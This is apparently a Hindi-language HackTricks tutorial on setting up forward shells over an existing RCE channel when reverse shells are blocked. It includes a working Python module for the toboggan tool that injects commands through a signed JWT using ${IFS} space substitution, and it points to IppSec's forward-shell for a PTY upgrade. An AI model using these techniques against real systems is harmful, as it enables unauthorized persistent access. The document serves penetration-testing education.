# <span class="translation-source-anchor" id="forward-shells-over-an-existing-rce-channel"></span>मौजूदा RCE चैनल पर फ़ॉरवर्ड शेल

{{#include ../banners/hacktricks-training.md}}


जब RCE उपलब्ध हो, लेकिन रिवर्स शेल को फ़ायरवॉल, NAT या आउटबाउंड फ़िल्टरिंग रोक रही हो, तो RCE चैनल पर फ़ॉरवर्ड शेल एक अर्ध-इंटरैक्टिव सत्र उपलब्ध करा सकता है।<sup>[[1]](#references)</sup>

इस काम के लिए सुझाया गया टूल [toboggan](https://github.com/n3rada/toboggan.git) है, जो कमांड निष्पादन प्रिमिटिव को एक इंटरैक्टिव सत्र में लपेटता है।<sup>[[1]](#references)</sup>

toboggan का उपयोग करने के लिए, अपने लक्ष्य सिस्टम के RCE संदर्भ के अनुरूप एक Python मॉड्यूल बनाएँ; इसके मॉड्यूल इंटरफ़ेस में `execute(command, timeout)` फ़ंक्शन अपेक्षित है, जो कमांड का आउटपुट लौटाता है।<sup>[[1]](#references)</sup> उदाहरण के लिए, `nix.py` नाम का मॉड्यूल इस तरह बनाया जा सकता है:

```python3
import jwt
import httpx

def execute(command: str, timeout: float = None) -> str:
    # Generate JWT Token embedding the command, using space-to-${IFS} substitution for command execution
    token = jwt.encode(
        {"cmd": command.replace(" ", "${IFS}")}, "!rLsQaHs#*&L7%F24zEUnWZ8AeMu7^", algorithm="HS256"
    )

    response = httpx.get(
        url="https://vulnerable.io:3200",
        headers={"Authorization": f"Bearer {token}"},
        timeout=timeout,
        # ||BURP||
        verify=False,
    )

    # Check if the request was successful
    response.raise_for_status()

    return response.text
```

मॉड्यूल को toboggan के मौजूदा कमांड-लाइन फ़ॉर्म के साथ चलाएँ:<sup>[[1]](#references)</sup>

```shell
toboggan nix.py
```

इससे इंटरैक्टिव सत्र शुरू होता है। बिल्ट-इन Burp Suite बैकएंड के लिए `toboggan --request burp_request.xml` का उपयोग करें; कमांड-रैपर बैकएंड के लिए `toboggan --exec-wrapper '<command_template>'` का उपयोग करें।<sup>[[1]](#references)</sup>

एक अन्य विकल्प `IppSec` का फ़ॉरवर्ड-शेल कार्यान्वयन है [**https://github.com/IppSec/forward-shell**](https://github.com/IppSec/forward-shell)।<sup>[[2]](#references)</sup>

आपको निम्नलिखित हिस्सों में बदलाव करने होंगे:<sup>[[2]](#references)</sup>

- कमज़ोर होस्ट का URL
- आपके पेलोड का प्रीफ़िक्स और सफ़िक्स (यदि कोई हो)
- पेलोड भेजने का तरीका (हेडर? डेटा? अतिरिक्त जानकारी?)

इसके बाद, आप **कमांड भेज** सकते हैं या पूरा PTY पाने के लिए **`upgrade` कमांड** का उपयोग कर सकते हैं; यह कार्यान्वयन लगभग 1.3 सेकंड के अंतराल पर आउटपुट की जाँच करता है।<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [टोबोगन](https://github.com/n3rada/toboggan)
- [2] [फ़ॉरवर्ड-शेल](https://github.com/IppSec/forward-shell)

{{#include ../banners/hacktricks-training.md}}
